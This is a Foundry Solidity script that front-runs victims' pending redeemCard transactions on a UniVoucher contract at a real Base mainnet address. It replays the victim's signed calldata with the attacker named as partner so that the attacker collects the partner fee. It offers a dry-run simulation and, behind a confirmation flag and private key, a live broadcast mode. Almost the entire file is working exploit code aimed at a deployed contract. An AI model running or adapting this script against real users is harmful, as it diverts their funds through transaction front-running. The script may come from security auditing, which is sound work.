// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

import "forge-std/Script.sol";

interface IUniVoucher {
    function redeemCard(string calldata cardId, address payable to, bytes calldata signature, address payable partner) external;
    function getCardData(string calldata cardId) external view returns (
        bool active, address tokenAddress, uint256 tokenAmount, uint256 feePaid,
        address creator, string memory message, string memory encryptedPrivateKey,
        address slotId, uint256 timestamp, address redeemedBy, address cancelledBy,
        address partnerAddress, uint256 finalizedTimestamp
    );
    function feePercentage() external view returns (uint256);
    function nextCardNumber() external view returns (uint256);
}

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
}

contract BroadcastFrontrun is Script {
    address constant UNI = 0x51553818203e38ce0E78e4dA05C07ac779ec5b58;

    function run() external {
        require(block.chainid == 8453, "wrong chain: expected Base chainId 8453");
        IUniVoucher uni = IUniVoucher(UNI);
        require(uni.feePercentage() == 100, "unexpected fee");

        string memory cardId = vm.envOr("VICTIM_CARD_ID", string(""));
        string memory toStr = vm.envOr("VICTIM_TO", string(""));
        string memory sigHex = vm.envOr("VICTIM_SIG", string(""));
        if (bytes(cardId).length == 0 || bytes(toStr).length == 0 || bytes(sigHex).length == 0) {
            console2.log("NO-GO: requires a live pending victim-signed redeemCard transaction");
            console2.log("Set VICTIM_CARD_ID, VICTIM_TO, VICTIM_SIG from observed victim calldata.");
            console2.log("No such pending transaction exists at pinned state; aborting without tx.");
            return;
        }
        address to = vm.parseAddress(toStr);
        bytes memory sig = vm.parseBytes(sigHex);
        require(sig.length == 65, "signature must be 65 bytes");
        (bool active,, uint256 amount,,,,,,, address redeemedBy,, address partner,) = uni.getCardData(cardId);
        require(active, "card not active");
        require(redeemedBy == address(0) && partner == address(0), "card already used");

        string memory pkStr = vm.envOr("PRIVATE_KEY", string(""));
        address attacker = bytes(pkStr).length > 0
            ? vm.addr(vm.parseUint(pkStr))
            : vm.envOr("ATTACKER_ADDRESS", address(0xA11CE));
        string memory confirm = vm.envOr("CONFIRM_BROADCAST", string("NO"));

        if (keccak256(bytes(confirm)) == keccak256(bytes("YES"))) {
            require(bytes(pkStr).length > 0, "PRIVATE_KEY required for broadcast");
            vm.startBroadcast(vm.parseUint(pkStr));
            uni.redeemCard(cardId, payable(to), sig, payable(attacker));
            vm.stopBroadcast();
            console2.log("BROADCAST submitted redeemCard with partner", attacker);
            console2.log("cardAmount", amount);
        } else {
            uint256 ethBefore = attacker.balance;
            (address token,,) = tokenOf(uni, cardId);
            uint256 tokBefore = token == address(0) ? 0 : IERC20(token).balanceOf(attacker);
            vm.prank(attacker);
            uni.redeemCard(cardId, payable(to), sig, payable(attacker));
            console2.log("DRY-RUN simulated partner gain:");
            console2.log("  token", token);
            console2.log("  ethWei", attacker.balance - ethBefore);
            console2.log("  tokenUnits", token == address(0) ? 0 : IERC20(token).balanceOf(attacker) - tokBefore);
            console2.log("cardAmount", amount);
        }
    }

    function tokenOf(IUniVoucher uni, string memory cardId) internal view returns (address token, uint256 amount, bool active) {
        (active, token, amount,,,,,,,,,,) = uni.getCardData(cardId);
    }
}
